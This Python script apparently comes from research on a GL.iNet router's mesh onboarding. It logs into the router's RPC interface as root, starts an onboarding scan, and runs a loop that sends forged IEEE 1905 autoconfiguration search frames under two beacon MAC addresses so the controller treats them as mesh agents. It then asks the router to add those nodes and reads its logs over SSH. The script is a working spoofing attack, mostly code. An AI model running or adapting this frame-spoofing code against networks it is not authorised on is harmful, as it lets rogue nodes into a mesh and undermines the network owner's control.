"""Real onboarding triggers found in gl-mesh controller.lua:
  trigger_onbd_scan  - flip onbd_scan_status to scanning
  add_nodes(maclist) - directly add nodes to the mesh
  onbd_scan_status   - read
Plus re-spoof the AP_AUTOCONFIGURATION_SEARCH from both beacons while scanning so the
controller decodes them as agent vie. Then watch node_add_status + wpslist + i1905d RX/TX."""
import os, sys, time, json, random, hashlib, threading
os.environ.setdefault("ProgramFiles", r"C:\Program Files")
np = r"C:\Program Files\Npcap\W64"
if np not in os.environ.get("PATH",""): os.environ["PATH"] = np + ";" + os.environ.get("PATH","")
sys.path.insert(0, os.getcwd())
from scapy.all import conf, sendp
import gl_router as G
from beryl_ssh import BerylSSH

MAC193 = "MAC_17"
MAC195 = "MAC_24"

def rpc():
    G.login("root", os.environ.get("GLPW","__GLPW__"))
    ch = G.rpc("challenge", {"username":"root"})["result"]
    cr = G.sha256_crypt(os.environ.get("GLPW","__GLPW__"), ch["salt"])
    sid = G.rpc("login", {"username":"root","hash":hashlib.sha256(
        ("root:%s:%s"%(cr,ch["nonce"])).encode()).hexdigest()})["result"]["sid"]
    def call(m, p=None):
        r = G.rpc("call",[sid,"mesh",m] + ([p] if p is not None else []))
        return r.get("result", r.get("error"))
    return call

call = rpc()

print("== [1] trigger_onbd_scan ==")
print(json.dumps(call("trigger_onbd_scan", {}))[:200])

# re-spoof SEARCH while scanning
d = json.load(open(r"e:\backup-j-drive-20261126\novel-writing\capture_beacon_frames.json"))
TEMPLATE = bytes.fromhex(d["i1905_mcast"][0][3])
IF = next((k for k in conf.ifaces if "3B1A51C4" in k.upper()), None)
MCAST = bytes.fromhex("0180c2000013")
def search_frame(mac):
    macb = bytes.fromhex(mac.replace(":",""))
    f = bytearray()
    f += MCAST + macb
    f += (0x893a).to_bytes(2,"big")
    f += b"\x00\x00"
    f += (0x0007).to_bytes(2,"big")
    f += random.randint(0,65535).to_bytes(2,"big")
    f += (0).to_bytes(1,"big") + (0xC0).to_bytes(1,"big")
    f += bytes(TEMPLATE[24:])   # Beryl's valid TLV body
    return bytes(f)

def spoof_loop(secs):
    end = time.time()+secs
    while time.time() < end:
        for mac in (MAC193, MAC195):
            try: sendp(search_frame(mac), iface=IF, loop=0, verbose=False)
            except Exception: pass
        time.sleep(2)

t = threading.Thread(target=spoof_loop, args=(40,), daemon=True); t.start()
time.sleep(8)

print("\n== [2] onbd_scan_status + node_add_status now ==")
st = call("get_status", {}).get("status", {}) if isinstance(call("get_status", {}), dict) else {}
print("onbd_scan:", st.get("onbd_scan_status"), "| node_add:", st.get("node_add_status"))

print("\n== [3] add_nodes(maclist = both beacons) ==")
r = call("add_nodes", {"maclist":[MAC193, MAC195]})
print(json.dumps(r)[:300])
time.sleep(5)

print("\n== [4] nodes_add_status / get_status after add_nodes ==")
print(json.dumps(call("nodes_add_status", {}) if True else None)[:200])
st = call("get_status", {})
if isinstance(st, dict) and "status" in st:
    st = st["status"]
print("onbd_scan:", st.get("onbd_scan_status"), "| node_add:", st.get("node_add_status"), "| onbd_code:", json.dumps(st.get("onbd_code")))
ws = call("get_wps_status", {})
print("wpslist:", json.dumps(ws.get("wpslist", []))[:400] if isinstance(ws, dict) else json.dumps(ws)[:300])

# i1905d side: did Beryl TX a response/assoc to the beacons?
b = BerylSSH()
rc, out, _ = b.run(
    "grep -ahE 'ac:8f:a9|e0:1f:2b|AP_AUTOCONFIG|adding|add node|onboarding' /var/log/i1905d.log /tmp/log/i1905d.log.0* 2>/dev/null | tail -20; "
    "echo '--- gl-mesh onboarding log ---'; "
    "grep -aE 'onboarding scan|adding agent|add nodes|node_add|trigger_onbd' /var/log/gl-mesh /var/log/gl-mesh-wld 2>/dev/null | tail -15",
    timeout=40)
print("\n== [5] i1905d / gl-mesh onboarding log ====")
print(out if out.strip() else "(empty)")
b.close()
print("DONE")


